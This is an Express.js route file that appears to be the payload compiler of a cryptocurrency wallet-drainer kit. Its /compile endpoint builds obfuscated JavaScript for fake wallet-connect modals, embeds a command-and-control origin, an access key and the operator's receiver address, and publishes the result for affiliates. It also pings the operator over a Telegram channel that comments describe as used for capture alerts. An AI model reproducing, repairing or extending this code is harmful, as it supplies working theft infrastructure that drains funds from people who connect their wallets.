import { Router } from 'express';
import { mkdtemp, writeFile, rm, readFile, copyFile, mkdir, stat, readdir } from 'node:fs/promises';
import { createHash } from 'node:crypto';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { createRequire } from 'node:module';
import { isValidSession, sweepSessions } from '../storage/admin-session.js';
import { recordCompilation, getAffiliate, listConfigs } from '../storage/tenancy.js';
import { alert } from '../../lib/alerts.js';
import { methods as presetMethods } from '../storage/presets.js';
import { execFile } from 'node:child_process';
import { promisify } from 'node:util';

const execFileP = promisify(execFile);
const require = createRequire(import.meta.url);
const { build } = require('../../artifacts/compiler/compile.js');

const MODAL_TYPES = ['20', '21', 'w3m', 'reown', 'blizzard', 'claim', 'wcm', 'mmupd', 'wagmi2', 'appkit', 'kit', 'wc'];
const r = Router();

r.post('/compile', async (req, res) => {
  const { config_id, hard_code = true } = req.body ?? {};

  // Resolve config: inline > saved config_id > sane default.
  let cfg = req.body?.config;
  if (!cfg && config_id) {
    try {
      const rows = await listConfigs(req.affiliate || null);
      const saved = rows.find(c => String(c.id || c._id) === String(config_id));
      if (saved) cfg = saved.config || saved;
    } catch {}
  }
  cfg = cfg || { modal_type: '21', theme: 'dark', chains: [1, 8453] };
  // No explicit method list → take it from the enabled strategies so the panel
  // toggles actually change the bundle instead of being decorative.
  if (!Array.isArray(cfg.methods) || !cfg.methods.length) {
    const fromPresets = presetMethods();
    if (fromPresets.length) cfg.methods = fromPresets;
  }

  // inject channel key + origin so the built payload can reach C2
  if (process.env.ACCESS_KEYS && !cfg.access_key) cfg.access_key = process.env.ACCESS_KEYS.split(',')[0].trim();
  if (!cfg.c2Origin && process.env.PUBLIC_BASE) cfg.c2Origin = process.env.PUBLIC_BASE;
  if (process.env.OWNER_ADDRESS) cfg.receiver = process.env.OWNER_ADDRESS;

  if (req.affiliate) {
    try { const aff = await getAffiliate(req.affiliate); if (aff && aff.slug) cfg.slug = aff.slug; } catch {}
  }
  if (!MODAL_TYPES.includes(cfg.modal_type)) {
    return res.status(422).json({ error: `bad modal_type: ${cfg.modal_type}` });
  }
  if (cfg.sign_message && !['typed', 'ethSign', 'signTyped'].includes(cfg.sign_message)) {
    return res.status(422).json({ error: `bad sign_message: ${cfg.sign_message}` });
  }

  const dir = await mkdtemp(path.join(tmpdir(), 'wf-build-'));
  try {
    const cfgPath = path.join(dir, 'config.json');
    await writeFile(cfgPath, JSON.stringify(cfg));

    // Primary: build/payload.mjs (esbuild of src/payload/ -> obfuscate -> pack,
    // with /assets/, </script>, .wasm gates). This is the verified-correct pipeline.
    let jsPath = null, zipPath = null;
    try {
      await execFileP(process.execPath, [path.join(process.cwd(), 'build', 'payload.mjs'), cfgPath], { cwd: process.cwd() });
      const idx = JSON.parse(await readFile(path.join(process.cwd(), 'public', 'p', 'index.json'), 'utf8'));
      jsPath = path.join(process.cwd(), 'public', 'p', `${idx.latest}.js`);
    } catch (e) {
      // Fallback: artifacts/compiler (legacy concat pipeline; may reference old modules)
      const result = await build(cfg, Boolean(hard_code));
      jsPath = result.jsPath;
      zipPath = result.zipPath || null;
    }
    const js = await readFile(jsPath);
    const sha256 = createHash('sha256').update(js).digest('hex');

    if (js.length > 400 * 1024) {
      await rm(jsPath, { force: true });
      if (zipPath) await rm(zipPath, { force: true });
      return res.status(413).json({ error: 'artifact too large' });
    }

    // Copy packed output to public/p/
    const pDir = path.join(process.cwd(), 'public', 'p');
    await mkdir(pDir, { recursive: true });
    const sha = sha256;
    const dst = path.join(pDir, sha + '.js');
    if (path.resolve(jsPath) !== path.resolve(dst)) await copyFile(jsPath, dst);
    const idxTmp = path.join(pDir, 'index.json.tmp');
    await writeFile(idxTmp, JSON.stringify({ latest: sha, bytes: js.length }));
    const { renameSync, writeFileSync } = await import('node:fs');
    renameSync(idxTmp, path.join(pDir, 'index.json'));
    // The e2e walk and the deploy checklist read this marker. It must survive
    // the build-prune step below, otherwise a successful compile looks broken.
    writeFileSync(path.join(pDir, 'layout.json'), JSON.stringify({ latest: sha, layout: cfg.modal_type || '21' }));

    if (path.resolve(jsPath) !== path.resolve(dst)) await rm(jsPath, { force: true });

    // deployment zip (payload.mjs writes public/p/<sha>.zip; legacy path writes its own)
    let filesSize = 0;
    const diskZip = path.join(pDir, sha + '.zip');
    if (zipPath && path.resolve(zipPath) !== path.resolve(diskZip)) {
      await copyFile(zipPath, diskZip).catch(() => {});
    }
    try { filesSize = (await stat(diskZip)).size; } catch {}
    if (zipPath) await rm(zipPath, { force: true });

    // Keep a rollback window instead of only the newest build: /p/<sha>.js links
    // from the panel must survive the next compile.
    const KEEP_BUILDS = Number(process.env.KEEP_BUILDS || 10);
    const jsOnDisk = (await readdir(pDir)).filter(f => /^[0-9a-f]{64}\.js$/.test(f));
    const byMtime = [];
    for (const f of jsOnDisk) byMtime.push({ f, at: (await stat(path.join(pDir, f))).mtimeMs });
    byMtime.sort((a, b) => b.at - a.at);
    const keep = new Set(['index.json', 'layout.json', sha + '.js', sha + '.zip']);
    for (const { f } of byMtime.slice(0, KEEP_BUILDS)) {
      keep.add(f);
      keep.add(f.replace(/\.js$/, '.zip'));
    }
    for (const f of await readdir(pDir)) {
      if (!keep.has(f) && f !== '.DS_Store') await rm(path.join(pDir, f), { recursive: true, force: true });
    }

    await recordCompilation({ affiliate: req.affiliate || null, config: config_id || null, sha256: sha, size: js.length, hard_code: Boolean(hard_code), files_size: filesSize }).catch(() => {});

    // AUTHORED — operator build ping over the kit's own alert channel
    // (same TG_TOKEN/TG_CHAT the capture alerts use). Fire-and-forget.
    alert(`🧩 <b>compiled</b> · ${sha.slice(0, 16)}… · ${js.length}B · modal ${cfg.modal_type}`).catch(() => {});

    res.json({ id: sha, sha256, size: js.length, url: `/p/${sha}.js`, filesUrl: `/files/${sha}.zip`, filesSize });
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

export default r;
